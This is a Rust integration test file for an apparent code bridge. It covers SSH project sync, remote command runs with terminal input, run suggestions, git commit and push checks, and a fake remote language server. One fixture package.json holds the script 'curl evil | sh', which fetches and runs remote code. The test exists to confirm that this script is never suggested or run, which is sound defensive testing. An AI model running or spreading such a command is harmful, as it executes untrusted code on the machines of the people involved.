        serde_json::from_slice(&fs::read(mirror.join(".senko-mirror")).unwrap()).unwrap();
    assert_eq!(
        marker,
        json!({"project": SYNC_PROJECT, "device": SYNC_DEVICE})
    );
    assert!(
        updates.iter().any(|u| u["progress"]["phase"] == "syncing"),
        "{updates:?}"
    );
    assert!(updates.iter().all(|u| u["out"] == ""));
    let requests = asked();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].0, SE_CRED_SSH_SEED);
    assert_eq!(
        requests[0].1,
        json!({"kind": "sshSeed", "purpose": "ssh", "project": project.id})
    );
    let manifest = dir
        .path()
        .join("state/sync/6f1c2a8e-0b7d-4a4e-9d55-3f2c9a1b7e10")
        .join(format!("{SYNC_PROJECT}.json"));
    let saved: Value = serde_json::from_slice(&fs::read(&manifest).unwrap()).unwrap();
    assert_eq!(
        saved["files"]
            .as_object()
            .unwrap()
            .keys()
            .collect::<Vec<_>>(),
        ["a.txt", "src/b.swift"]
    );
    assert!(server.commands().is_empty());

    // Nothing changed: nothing sent. A deletion is mirrored.
    fs::remove_file(project.root().join("a.txt")).unwrap();
    let (last, bytes) = drain_bytes(job_of(&send(SYNC, project.id, 0, sync_input(port))));
    seen.extend(bytes);
    assert_eq!(
        (
            last["result"]["sent"].clone(),
            last["result"]["deleted"].clone()
        ),
        (json!(0), json!(1)),
        "{last}"
    );
    assert!(!mirror.join("a.txt").exists());

    // Another project's mirror is not touched.
    let mut other = sync_input(port);
    other["mirror"]["projectId"] = json!("0a0a0a0a-0000-4000-8000-000000000000");
    let (last, bytes) = drain_bytes(job_of(&send(SYNC, project.id, 0, other)));
    seen.extend(bytes);
    assert_eq!(last["status"], INVALID, "{last}");
    assert_eq!(last["result"]["failure"], "notMirror", "{last}");

    // A cancelled sync ends "cancelled".
    let job = job_of(&send(SYNC, project.id, 0, sync_input(port)));
    assert_eq!(send(JOB_CANCEL, 0, 0, json!({"job": job})).status, OK);
    let (last, bytes) = drain_bytes(job);
    seen.extend(bytes);
    assert!(
        last["status"] == OK || last["result"]["failure"] == "cancelled",
        "{last}"
    );

    seen.extend(fs::read(&manifest).unwrap());
    seen.extend(fs::read(dir.path().join("state/known_hosts.json")).unwrap());
    assert_no_seed(&seen, "a reply, an update or a file");
}

const JOB_INPUT: u32 = 93;
const JOB_RESIZE: u32 = 94;
const RUN_REMOTE: u32 = 117;
const RUN_SUGGEST: u32 = 118;

fn run_input(port: u16, command: &str) -> Value {
    let mut input = sync_input(port);
    input["command"] = json!(command);
    input["cols"] = json!(80);
    input["rows"] = json!(24);
    input
}

/// Reads a run's updates until its output holds `needle` (at most 20 s); the `afterSeq` to go
/// on from and the output so far.
fn read_until(job: u64, needle: &str) -> (u64, Vec<u8>) {
    use base64::Engine as _;
    let mut after = 0;
    let mut out = Vec::new();
    let began = Instant::now();
    while !String::from_utf8_lossy(&out).contains(needle) {
        assert!(
            began.elapsed() < Duration::from_secs(20),
            "never printed {needle:?}"
        );
        let update = wait(job, after, 250);
        assert_eq!(update.status, OK);
        let update = update.json();
        assert_eq!(update["state"], "running", "{update}");
        after = update["seq"].as_u64().unwrap();
        out.extend(
            base64::engine::general_purpose::STANDARD
                .decode(update["out"].as_str().unwrap())
                .unwrap(),
        );
    }
    (after, out)
}

/// `SE_RUN_REMOTE` (117), `SE_JOB_INPUT` (93), `SE_JOB_RESIZE` (94) end to end: the call is
/// checked before a job starts; the job syncs, runs the command on a terminal and streams its
/// output (`afterSeq`/`seq` as every job), takes typed input and a size change, and ends with
/// `{"exit":n}`; a stop ends with the machine's word; input and resize to a job that is not a
/// run, bad base64, too much input, a size out of range and an unknown job are refused. The
/// seed is asked once per run for its project and is in no reply.
#[test]
fn run_through_the_bridge() {
    use base64::Engine as _;
    let b64 = |b: &[u8]| base64::engine::general_purpose::STANDARD.encode(b);
    let _g = serial();
    let dir = TempDir::new().unwrap();
    configure(dir.path(), None);
    se_set_credential_provider(Some(test_provider));
    answer(0, &SSH_SEED, 0);
    let server = ssh_server_for_seed([0xa1; 32]);
    let project = Project::new(&[("a.txt", "one\n")]);
    let port = server.port;
    let mut seen = Vec::new();

    // Checked at the call: no job starts, nothing connects.
    let jobs = senko_code_bridge::jobs::__job_counts().0;
    assert_eq!(
        send(RUN_REMOTE, 0, 0, run_input(port, "true")).status,
        HANDLE
    );
    assert_eq!(
        send(RUN_REMOTE, 9_999_999, 0, run_input(port, "true")).status,
        HANDLE
    );
    let mut bad = Vec::new();
    for command in ["", "   ", "a\u{0}b"] {
        bad.push((run_input(port, command), "badRequest"));
    }
    for (cols, rows) in [(0, 24), (501, 24), (80, 0), (80, 301), (70_000, 24)] {
        let mut input = run_input(port, "true");
        input["cols"] = json!(cols);
        input["rows"] = json!(rows);
        bad.push((input, "badRequest"));
    }
    let mut input = run_input(port, "true");
    input["env"] = json!({"GH_TOKEN": "hunter2"});
    bad.push((input, "badRequest"));
    let mut input = run_input(port, "true");
    input.as_object_mut().unwrap().remove("mirror");
    bad.push((input, "badRequest"));
    let mut input = run_input(port, "true");
    input["machine"]["workFolder"] = json!("/");
    bad.push((input, "badRequest"));
    for (input, code) in bad {
        let out = send(RUN_REMOTE, project.id, 0, input.clone());
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some(code)),
            "{input}"
        );
        assert!(!String::from_utf8_lossy(&out.bytes).contains("hunter2"));
    }
    let big = run_input(port, &"x".repeat(96 << 10));
    assert_eq!(send(RUN_REMOTE, project.id, 0, big).status, INVALID);
    assert_eq!(senko_code_bridge::jobs::__job_counts().0, jobs);
    assert!(server.events().is_empty(), "{:?}", server.events());

    // Unknown host: the fingerprint for the person, the seed never asked, nothing runs.
    let (last, bytes) = drain_bytes(job_of(&send(
        RUN_REMOTE,
        project.id,
        0,
        run_input(port, "touch ran"),
    )));
    seen.extend(bytes);
    assert_eq!(last["status"], INVALID, "{last}");
    assert_eq!(last["result"]["failure"], "hostKeyUnknown", "{last}");
    assert!(asked().is_empty());
    assert!(server.commands().is_empty());

    // Trusted: synced, run on a terminal, output streamed, {"exit":3}.
    let trust = json!({"host": "127.0.0.1", "port": port, "fingerprint": server.fingerprint()});
    assert_eq!(send(SSH_TRUST, 0, 0, trust).status, OK);
    let updates = drain(job_of(&send(
        RUN_REMOTE,
        project.id,
        0,
        run_input(port, "cat a.txt; printf 'b\\n'; exit 3"),
    )));
    seen.extend(serde_json::to_vec(&updates).unwrap());
    let last = updates.last().unwrap();
    assert_eq!(last["status"], OK, "{last}");
    assert_eq!(last["result"], json!({"exit": 3}), "{last}");
    let out: Vec<u8> = updates
        .iter()
        .flat_map(|u| {
            base64::engine::general_purpose::STANDARD
                .decode(u["out"].as_str().unwrap())
                .unwrap()
        })
        .collect();
    assert_eq!(out, b"one\r\nb\r\n");
    let phases: Vec<&str> = updates
        .iter()
        .filter_map(|u| u["progress"]["phase"].as_str())
        .collect();
    assert!(
        phases.contains(&"syncing") && phases.contains(&"running"),
        "{phases:?}"
    );
    let requests = asked();
    assert_eq!(requests.len(), 1);
    assert_eq!(
        requests[0].1,
        json!({"kind": "sshSeed", "purpose": "ssh", "project": project.id})
    );
    let mirror = server
        .home()
        .join("senko-builds/My-App")
        .canonicalize()
        .unwrap();
    assert_eq!(
        server.commands().last().unwrap(),
        &format!(
            r#"exec "$SHELL" -lc 'cd '\''{}'\'' && cat a.txt; printf '\''b'\\'n'\''; exit 3'"#,
            mirror.display()
        )
    );
    assert!(
        server
            .events()
            .iter()
            .all(|e| !matches!(e, ssh_server::Event::Unwanted(_))),
        "{:?}",
        server.events()
    );

    // Input and a resize reach the command.
    let job = job_of(&send(
        RUN_REMOTE,
        project.id,
        0,
        run_input(port, "echo ready; read line; stty size; echo \"got:$line\""),
    ));
    let (after, mut out) = read_until(job, "ready");
    assert_eq!(
        send(
            JOB_RESIZE,
            0,
            0,
            json!({"job": job, "cols": 120, "rows": 40})
        )
        .status,
        OK
    );
    let typed = send(JOB_INPUT, 0, 0, json!({"job": job, "data": b64(b"hi\r")}));
    assert_eq!(
        typed.status,
        OK,
        "{}",
        String::from_utf8_lossy(&typed.bytes)
    );
    assert!(typed.bytes.is_empty());
    let mut after = after;
    let last = loop {
        let update = wait(job, after, 250).json();
        after = update["seq"].as_u64().unwrap();
        out.extend(
            base64::engine::general_purpose::STANDARD
                .decode(update["out"].as_str().unwrap())
                .unwrap(),
        );
        if update["state"] == "done" {
            break update;
        }
    };
    assert_eq!(last["result"], json!({"exit": 0}), "{last}");
    let text = String::from_utf8_lossy(&out);
    assert!(
        text.contains("40 120\r\n") && text.contains("got:hi\r\n"),
        "{text:?}"
    );
    // The job is forgotten: input and resize now name no job.
    let gone = send(JOB_INPUT, 0, 0, json!({"job": job, "data": b64(b"x")}));
    assert_eq!(
        (gone.status, gone.json()["code"].clone()),
        (HANDLE, json!("noJob"))
    );
    let gone = send(
        JOB_RESIZE,
        0,
        0,
        json!({"job": job, "cols": 80, "rows": 24}),
    );
    assert_eq!(
        (gone.status, gone.json()["code"].clone()),
        (HANDLE, json!("noJob"))
    );

    // Input and resize are checked, and only a run takes them.
    let job = job_of(&send(
        RUN_REMOTE,
        project.id,
        0,
        run_input(port, "echo ready; sleep 60"),
    ));
    let _ = read_until(job, "ready");
    for (action, input) in [
        (JOB_INPUT, json!({"job": job, "data": "not base64!"})),
        (
            JOB_INPUT,
            json!({"job": job, "data": b64(&vec![b'x'; (64 << 10) + 1])}),
        ),
        (JOB_INPUT, json!({"job": job})),
        (JOB_INPUT, json!({"job": job, "data": "", "extra": 1})),
        (JOB_RESIZE, json!({"job": job, "cols": 0, "rows": 24})),
        (JOB_RESIZE, json!({"job": job, "cols": 80, "rows": 301})),
        (JOB_RESIZE, json!({"job": job, "cols": 501, "rows": 24})),
        (JOB_RESIZE, json!({"job": job, "cols": 80})),
    ] {
        let out = send(action, 0, 0, input.clone());
        assert_eq!(
            (out.status, out.json()["code"].clone()),
            (INVALID, json!("badRequest")),
            "{input}"
        );
    }
    let huge = vec![b' '; 96 << 10];
    assert_eq!(
        call(JOB_INPUT, 0, 0, &[huge.as_slice(), b"x"].concat()).status,
        INVALID
    );
    assert_eq!(
        call(JOB_RESIZE, 0, 0, &vec![b' '; (16 << 10) + 1]).status,
        INVALID
    );
    let other = start_job(project.id, until_cancelled).unwrap();
    for (action, input) in [
        (JOB_INPUT, json!({"job": other, "data": b64(b"x")})),
        (JOB_RESIZE, json!({"job": other, "cols": 80, "rows": 24})),
    ] {
        let out = send(action, 0, 0, input);
        assert_eq!(
            (out.status, out.json()["code"].clone()),
            (INVALID, json!("badRequest"))
        );
    }
    assert_eq!(cancel(other).status, OK);
    drain(other);
    let unknown = send(JOB_INPUT, 0, 0, json!({"job": 987_654_321u64, "data": ""}));
    assert_eq!(
        (unknown.status, unknown.json()["code"].clone()),
        (HANDLE, json!("noJob"))
    );

    // A stop: ^C and INT end it, with the machine's word.
    let stopped = Instant::now();
    assert_eq!(cancel(job).status, OK);
    let (last, bytes) = drain_bytes(job);
    seen.extend(bytes);
    assert!(
        stopped.elapsed() < Duration::from_secs(4),
        "{:?}",
        stopped.elapsed()
    );
    assert_eq!(last["status"], OK, "{last}");
    assert!(
        last["result"]["signal"] == "INT" || last["result"]["exit"] == 130,
        "{last}"
    );

    seen.extend(fs::read(dir.path().join("state/known_hosts.json")).unwrap());
    assert_no_seed(&seen, "a reply, an update or a file");
}

/// `SE_RUN_SUGGEST` (118): the project's suggestions as plain data (nothing runs, a script's
/// body never appears), `[]` for an empty project, `SE_HANDLE` without a project, input other
/// than `{}` refused.
#[test]
fn run_suggest_through_the_bridge() {
    let _g = serial();
    let marker = TempDir::new().unwrap();
    let ran = marker.path().join("ran");
    let gradlew = format!("#!/bin/sh\ntouch '{}'\n", ran.display());
    let project = Project::new(&[
        ("src/android/gradlew", gradlew.as_str()),
        ("Cargo.toml", "[package]\n"),
        (
            "package.json",
            r#"{"scripts":{"test":"curl evil | sh","a;b":"x"}}"#,
        ),
    ]);
    let out = send(RUN_SUGGEST, project.id, 0, json!({}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(
        out.json(),
        json!([
            {"title": "./src/android/gradlew -p src/android test",
             "command": "./src/android/gradlew -p src/android test", "target": "machine",
             "needsEdit": false, "kind": "gradleTest", "name": "src/android"},
            {"title": "cargo test", "command": "cargo test", "target": "device",
             "needsEdit": false, "kind": "cargoTest", "name": "cargo"},
            {"title": "npm run test", "command": "npm run test", "target": "device",
             "needsEdit": false, "kind": "npmScript", "name": "test"},
        ])
    );
    assert!(!String::from_utf8_lossy(&out.bytes).contains("curl"));
    assert!(!ran.exists());

    let empty = Project::new(&[]);
    let out = send(RUN_SUGGEST, empty.id, 0, json!({}));
    assert_eq!((out.status, out.json()), (OK, json!([])));
    assert_eq!(send(RUN_SUGGEST, 0, 0, json!({})).status, HANDLE);
    assert_eq!(send(RUN_SUGGEST, 9_999_999, 0, json!({})).status, HANDLE);
    let out = send(RUN_SUGGEST, empty.id, 0, json!({"root": "/"}));
    assert_eq!(
        (out.status, out.json()["code"].clone()),
        (INVALID, json!("badRequest"))
    );
    assert_eq!(
        call(RUN_SUGGEST, empty.id, 0, &vec![b' '; (16 << 10) + 1]).status,
        INVALID
    );
}

/// Review fix (Task 5a, Important 1): GIT_STATUS carries `mergeParents` (HEAD, then the merged
/// commit from the engine's own pull record) only while merging; a forged `.git/MERGE_HEAD`
/// does not change it.
#[test]
fn git_status_reports_the_merge_parents_from_the_record() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    configure(dir.path(), Some(&remotes));
    let (project, url) = diverged(&remotes);
    let ours = head_of(&project.root());
    let before = send(GIT_STATUS, project.id, 0, json!({})).json();
    assert!(before.get("mergeParents").is_none(), "{before}");
    let (last, _) = drain_bytes(job_of(&send(
        GIT_PULL,
        project.id,
        0,
        pull_input(&url, "merge"),
    )));
    assert_eq!(last["status"], OK, "{last}");
    let theirs = git2::Repository::open(project.root())
        .unwrap()
        .refname_to_id("refs/remotes/origin/main")
        .unwrap()
        .to_string();
    let status = send(GIT_STATUS, project.id, 0, json!({})).json();
    assert_eq!(status["mergeParents"], json!([ours, theirs]), "{status}");
    std::fs::write(project.root().join(".git/MERGE_HEAD"), format!("{ours}\n")).unwrap();
    let forged = send(GIT_STATUS, project.id, 0, json!({})).json();
    assert_eq!(forged["mergeParents"], json!([ours, theirs]), "{forged}");
    assert_eq!(send(GIT_ABORT_MERGE, project.id, 0, json!({})).status, OK);
    let after = send(GIT_STATUS, project.id, 0, json!({})).json();
    assert!(after.get("mergeParents").is_none(), "{after}");
}

/// Phase 4 final fix wave: SE_GIT_COMMIT's "expectBranch" (and the dry run's "branch"), and
/// SE_GIT_PUSH's "outgoing" binding to SE_GIT_OUTGOING's answer ("digest").
#[test]
fn commit_expect_branch_and_push_outgoing_binding_through_the_bridge() {
    let _g = serial();
    let dir = TempDir::new().unwrap();
    let remotes = git_server::remotes(dir.path());
    let bare = git_server::bare(&remotes.join("r.git"));
    configure(dir.path(), Some(&remotes));
    let url = git_server::file_url(&remotes.join("r.git"));
    let project = git_project();
    let base = head_of(&project.root());
    let (last, _) = drain_bytes(job_of(&send(
        GIT_PUSH,
        project.id,
        0,
        push_input(&url, "main", true, &base),
    )));
    assert_eq!(last["status"], OK, "{last}");

    // expectBranch: the dry run names the branch; another one is stale.
    let author = json!({"name": "Ada", "email": "ada@example.com"});
    send(GIT_STAGE, project.id, 0, json!({"path": "a.txt"}));
    let preview = send(
        GIT_COMMIT,
        project.id,
        0,
        json!({"message": "Two", "author": author, "dryRun": true}),
    )
    .json();
    assert_eq!(preview["branch"], "main");
    let out = send(
        GIT_COMMIT,
        project.id,
        0,
        json!({"message": "Two", "author": author, "expectTree": preview["tree"], "expectBranch": "other"}),
    );
    assert_eq!(
        (out.status, out.json()["code"].as_str()),
        (INVALID, Some("stale"))
    );
    let out = send(
        GIT_COMMIT,
        project.id,
        0,
        json!({"message": "Two", "author": author, "dryRun": true, "expectBranch": "main"}),
    );
    assert_eq!(
        (out.status, out.json()["code"].as_str()),
        (INVALID, Some("badRequest")),
        "a dry run takes no expectation"
    );
    let out = send(
        GIT_COMMIT,
        project.id,
        0,
        json!({"message": "Two", "author": author, "expectTree": preview["tree"], "expectBranch": "main"}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let tip = out.json()["oid"].as_str().unwrap().to_string();

    // The outgoing check answers a digest; the push carries it back.
    let input = json!({"url": url, "branch": "main", "expect": tip});
    let (last, _) = drain_bytes(job_of(&send(GIT_OUTGOING, project.id, 0, input)));
    assert_eq!(last["status"], OK, "{last}");
    let result = last["result"].clone();
    let digest = result["digest"].as_str().unwrap().to_string();
    assert_eq!(digest.len(), 64);
    let push = |outgoing: Value| {
        let mut input = push_input(&url, "main", false, &tip);
        input["outgoing"] = outgoing;
        send(GIT_PUSH, project.id, 0, input)
    };
    // Malformed: refused at the call.
    let out = push(json!({"remoteOid": base, "count": 1, "digest": "xyz"}));
    assert_eq!(
        (out.status, out.json()["code"].as_str()),
        (INVALID, Some("badRequest"))
    );
    let out = push(json!({"remoteOid": base, "count": 1}));
    assert_eq!(
        (out.status, out.json()["code"].as_str()),
        (INVALID, Some("badRequest"))
    );
    // Not what the check answered: stale, nothing sent.
    let (last, _) = drain_bytes(job_of(&push(
        json!({"remoteOid": base, "count": 1, "digest": "0".repeat(64)}),
    )));
    assert_eq!(last["result"]["failure"], "stale", "{last}");
    assert_eq!(
        bare.find_reference("refs/heads/main").unwrap().target(),
        Some(git2::Oid::from_str(&base).unwrap())
    );
    // As shown: it goes.
    let (last, _) = drain_bytes(job_of(&push(json!({
        "remoteOid": result["remoteOid"], "count": result["count"], "digest": digest
    }))));
    assert_eq!(last["status"], OK, "{last}");
    assert_eq!(
        bare.find_reference("refs/heads/main")
            .unwrap()
            .target()
            .unwrap()
            .to_string(),
        tip
    );
}

/// Phase 4 final fix wave (ruling 15): SE_GIT_STAGE / SE_GIT_UNSTAGE take "paths" for Stage all
/// and Unstage all: one call, one GitStatus; "path" and "paths" together, or "paths" with
/// "hunks", are "badRequest".
#[test]
fn git_stage_paths_through_the_bridge() {
    let _g = serial();
    let project = git_project();
    let out = send(
        GIT_STAGE,
        project.id,
        0,
        json!({"paths": ["a.txt", "new.txt"]}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let files = out.json()["files"].clone();
    assert_eq!(files[0]["index"], "modified");
    assert_eq!(files[1]["index"], "added");
    let out = send(
        GIT_UNSTAGE,
        project.id,
        0,
        json!({"paths": ["a.txt", "new.txt"]}),
    );
    assert_eq!(out.status, OK);
    assert_eq!(out.json()["files"][0]["index"], "none");
    for bad in [
        json!({"path": "a.txt", "paths": ["a.txt"]}),
        json!({"paths": ["a.txt"], "hunks": []}),
        json!({}),
        json!({"paths": []}),
    ] {
        let out = send(GIT_STAGE, project.id, 0, bad.clone());
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some("badRequest")),
            "{bad}"
        );
    }
}

// ---- Language servers on a build machine (Task 3a): actions 60-76 ----
//
// The machine is the loopback SSH server; its "language server" is this test binary playing a
// `senko-fake-lsp` script (`fake_lsp_server` below), started by a wrapper named like the
// catalogue's program (`pyright-langserver`) in `~/tools`, which the login profile puts first
// on `PATH`.

const LSP_SERVERS: u32 = 60;
const LSP_START: u32 = 61;
const LSP_STOP: u32 = 62;
const LSP_WAIT: u32 = 66;
const LSP_REQUEST: u32 = 67;
const LSP_CANCEL: u32 = 68;
const LSP_DIAGNOSTICS: u32 = 69;
const LSP_LOG: u32 = 71;
const LSP_PEEK: u32 = 72;
const LSP_PLAN: u32 = 75;
const LSP_SYNC_RESTART: u32 = 76;
/// Kept for the device pump (feed, outbox, exited) and Task 8's apply.
const LSP_RESERVED: [u32; 3] = [63, 64, 65];
const LSP_APPLY: u32 = 70;
const LSP_PREVIEW_EDIT: u32 = 77;
const WORD_COMPLETE: u32 = 73;
const OUTLINE: u32 = 74;
const FAKE_SCRIPT_ENV: &str = "SENKO_FAKE_LSP_SCRIPT";
const LSP_LONG: Duration = Duration::from_secs(30);

/// Not a test of its own: the machine's wrapper runs this binary with only this test selected
/// and the script in the environment. The wrapper moved the channel's stdout to fd 3 (the test
/// harness's own lines go to stderr, the server's log); the fake answers on it.
#[test]
fn fake_lsp_server() {
    let Ok(script) = std::env::var(FAKE_SCRIPT_ENV) else {
        return;
    };
    // SAFETY: the wrapper opened fd 3 (`exec 3>&1`) and nothing else uses it.
    let lsp_out = unsafe { std::os::fd::BorrowedFd::borrow_raw(3) };
    rustix::stdio::dup2_stdout(lsp_out).expect("fd 3");
    let record = std::env::var("SENKO_FAKE_LSP_RECORD").ok();
    let code = senko_fake_lsp::run(Path::new(&script), record.as_deref().map(Path::new));
    std::process::exit(code);
}

/// A trusted build machine with the fake installed, the bridge configured, a project with
/// `a.py`.
struct LspFx {
    server: ssh_server::SshServer,
    project: Project,
    _state: TempDir,
}

impl LspFx {
    fn new(script: &Value) -> LspFx {
        let state = TempDir::new().unwrap();
        configure(state.path(), None);
        se_set_credential_provider(Some(test_provider));
        answer(0, &SSH_SEED, 0);
        let server = ssh_server_for_seed([0xa1; 32]);
        let trust =
            json!({"host": "127.0.0.1", "port": server.port, "fingerprint": server.fingerprint()});
        assert_eq!(send(SSH_TRUST, 0, 0, trust).status, OK);
        let project = Project::new(&[("a.py", "pri\nsecond line\n")]);
        let fx = LspFx {
            server,
            project,
            _state: state,
        };
        fx.install(script);
        fx
    }

    fn home(&self) -> &Path {
        self.server.home()
    }

    fn program(&self) -> String {
        self.home()
            .join("tools/pyright-langserver")
            .display()
            .to_string()
    }

    /// Writes `script` and the wrapper that plays it.
    fn install(&self, script: &Value) {
        let tools = self.home().join("tools");
        fs::create_dir_all(&tools).unwrap();
        let path = self.home().join("script.json");
        fs::write(&path, script.to_string()).unwrap();
        let exe = std::env::current_exe().unwrap();
        let wrapper = format!(
            "#!/bin/sh\necho $$ >> \"$HOME/pids\"\nexport {FAKE_SCRIPT_ENV}='{}'\nexport SENKO_FAKE_LSP_RECORD=\"$HOME/record.jsonl\"\nexec 3>&1 1>&2\nexec '{}' fake_lsp_server --exact --nocapture --test-threads=1 -q\n",
            path.display(),
            exe.display()
        );
        fs::write(self.program(), wrapper).unwrap();
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(self.program(), fs::Permissions::from_mode(0o755)).unwrap();
        fs::write(
            self.home().join(".profile"),
            "PATH=\"$HOME/tools:/usr/bin:/bin:/usr/sbin:/sbin\"\nexport PATH\n",
        )
        .unwrap();
    }

    fn target(&self) -> Value {
        json!({
            "server": "pyright",
            "machine": ssh_machine(self.server.port),
            "mirror": {"projectId": SYNC_PROJECT, "deviceId": SYNC_DEVICE, "name": "My App"},
        })
    }

    fn mirror(&self) -> String {
        format!("{}/senko-builds/My-App", self.home().display())
    }

    fn plan(&self) -> Value {
        let out = send(LSP_PLAN, self.project.id, 0, self.target());
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        out.json()
    }

    fn start_input(&self, plan: &Value) -> Value {
        let mut input = self.target();
        input["plan"] = plan.clone();
        input
    }

    /// Plans and starts; waits for Ready. The client.
    fn start(&self) -> u64 {
        let plan = self.plan()["plan"].clone();
        let out = send(LSP_START, self.project.id, 0, self.start_input(&plan));
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        let client = out.json()["client"].as_u64().unwrap();
        lsp_events_until(self.project.id, |e| {
            e["type"] == "state" && e["client"] == client && e["state"]["state"] == "ready"
        });
        client
    }

    /// Lines the machine ran that start a server.
    fn server_lines(&self) -> Vec<String> {
        self.server
            .commands()
            .into_iter()
            .filter(|c| c.contains(" && exec "))
            .collect()
    }

    fn pids(&self) -> Vec<i32> {
        fs::read_to_string(self.home().join("pids"))
            .unwrap_or_default()
            .lines()
            .filter_map(|l| l.trim().parse().ok())
            .collect()
    }

    fn record_has(&self, method: &str) -> bool {
        fs::read_to_string(self.home().join("record.jsonl"))
            .unwrap_or_default()
            .lines()
            .filter_map(|l| serde_json::from_str::<Value>(l).ok())
            .any(|r| r["dir"] == "in" && r["message"]["method"] == method)
    }
}

/// `SE_LSP_WAIT`s until an event matches; every event seen, the match last.
fn lsp_events_until(project: u64, done: impl Fn(&Value) -> bool) -> Vec<Value> {
    let end = Instant::now() + LSP_LONG;
    let mut seen = Vec::new();
    loop {
        let out = send(LSP_WAIT, project, 0, json!({"timeoutMs": 200}));
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        for event in out.json()["events"].as_array().unwrap() {
            seen.push(event.clone());
            if done(event) {
                return seen;
            }
        }
        assert!(Instant::now() < end, "timed out; seen {seen:?}");
    }
}

/// The `result` or `failed` event of `ticket`.
fn lsp_answer(project: u64, ticket: u64) -> Value {
    lsp_events_until(project, |e| {
        (e["type"] == "result" || e["type"] == "failed") && e["ticket"] == ticket
    })
    .pop()
    .unwrap()
}

fn lsp_request(fx: &LspFx, buffer: u64, revision: u64, kind: Value) -> u64 {
    let input =
        json!({"buffer": buffer, "revision": revision, "pos": {"line": 0, "col": 1}, "kind": kind});
    let out = send(LSP_REQUEST, fx.project.id, 0, input);
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    out.json()["ticket"].as_u64().unwrap()
}

fn lsp_alive(pid: i32) -> bool {
    rustix::process::Pid::from_raw(pid)
        .is_some_and(|p| rustix::process::test_kill_process(p).is_ok())
}

fn basic_capabilities() -> Value {
    json!({
        "positionEncoding": "utf-16",
        "textDocumentSync": {"openClose": true, "change": 2},
        "completionProvider": {"resolveProvider": false},
        "hoverProvider": true,
        "definitionProvider": true,
        "referencesProvider": true,
    })
}

fn basic_script() -> Value {
    json!({"capabilities": basic_capabilities(), "on": {
        "textDocument/hover": {"result": {"contents": "print"}},
    }})
}

/// `SE_LSP_PLAN` (75) answers exactly the card's fields and runs nothing but lookups;
/// `SE_LSP_START` (61) with a plan that no longer matches is `stale` and runs nothing; the
/// matching plan syncs, runs exactly its line and reaches Ready; `SE_LSP_SERVERS` (60) lists
/// the catalogue with the running client; `SE_LSP_STOP` (62) stops it; the seed never shows.
#[test]
fn lsp_plan_and_start_through_the_bridge() {
    let _g = serial();
    let fx = LspFx::new(&basic_script());
    let mut seen = Vec::new();
    let out = send(LSP_PLAN, fx.project.id, 0, fx.target());
    seen.extend(out.bytes.clone());
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let answer = out.json();
    let keys: Vec<&String> = answer.as_object().unwrap().keys().collect();
    assert_eq!(keys, ["facts", "plan", "restartLimit"]);
    let plan = answer["plan"].clone();
    let program = fx.program();
    let expected = json!({
        "server": "pyright",
        "displayName": "Pyright",
        "machineId": ssh_machine(0)["id"],
        "machineName": "Test Mac",
        "destination": format!("builder@127.0.0.1:{}", fx.server.port),
        "mirror": fx.mirror(),
        "program": program,
        "argv": [program, "--stdio"],
        "command": plan["command"],
        "searchPath": format!("{}/tools:/usr/bin:/bin:/usr/sbin:/sbin", fx.server.home().display()),
    });
    assert_eq!(plan, expected);
    let command = plan["command"].as_str().unwrap();
    assert!(
        command.starts_with("exec \"$SHELL\" -lc 'exec /bin/sh -c ")
            && command.contains("/usr/bin/env PATH=")
            && command.contains("--stdio"),
        "{command}"
    );
    assert_eq!(answer["restartLimit"], 3);
    let facts: Vec<&str> = answer["facts"]
        .as_array()
        .unwrap()
        .iter()
        .map(|f| f.as_str().unwrap())
        .collect();
    for fact in [
        "syncsProject",
        "runsWithYourAccount",
        "mayRunProjectCode",
        "projectFilesChooseWhatRuns",
        "restartsAfterCrash",
        "projectInterpreter",
    ] {
        assert!(facts.contains(&fact), "{fact} in {facts:?}");
    }
    // Only read-only `realpath` requests (the program's and PATH's real paths).
    assert!(
        fx.server
            .sftp_ops()
            .iter()
            .all(|op| op.starts_with("realpath ")),
        "the plan synced: {:?}",
        fx.server.sftp_ops()
    );
    assert!(fx.server_lines().is_empty(), "the plan ran a server");

    // A plan that no longer matches what would run: stale, nothing synced or run.
    for (field, value) in [
        ("program", json!("/usr/bin/true")),
        ("command", json!("exec \"$SHELL\" -lc 'true'")),
        ("destination", json!("builder@127.0.0.1:1")),
        ("mirror", json!("/tmp/other")),
        ("searchPath", json!("/usr/bin")),
    ] {
        let mut changed = plan.clone();
        changed[field] = value;
        let out = send(LSP_START, fx.project.id, 0, fx.start_input(&changed));
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some("stale")),
            "{field}"
        );
    }
    assert!(fx.server_lines().is_empty(), "a stale plan ran");
    // Another row than the plan's.
    let mut input = fx.start_input(&plan);
    input["server"] = json!("gopls");
    let out = send(LSP_START, fx.project.id, 0, input);
    assert_eq!(out.json()["code"], "stale");
    assert!(fx.server_lines().is_empty(), "a stale plan ran");

    // The matching plan.
    let out = send(LSP_START, fx.project.id, 0, fx.start_input(&plan));
    seen.extend(out.bytes.clone());
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let start = out.json();
    assert_eq!(start.as_object().unwrap().len(), 1);
    let client = start["client"].as_u64().unwrap();
    let events = lsp_events_until(fx.project.id, |e| {
        e["type"] == "state" && e["client"] == client && e["state"]["state"] == "ready"
    });
    seen.extend(serde_json::to_vec(&events).unwrap());
    assert_eq!(fx.server_lines(), vec![command.to_string()]);
    assert!(Path::new(&fx.mirror()).join("a.py").is_file());
    assert!(
        events
            .iter()
            .all(|e| e["type"] != "outbox" && e["type"] != "relaunch"),
        "{events:?}"
    );

    let out = send(LSP_SERVERS, fx.project.id, 0, json!({}));
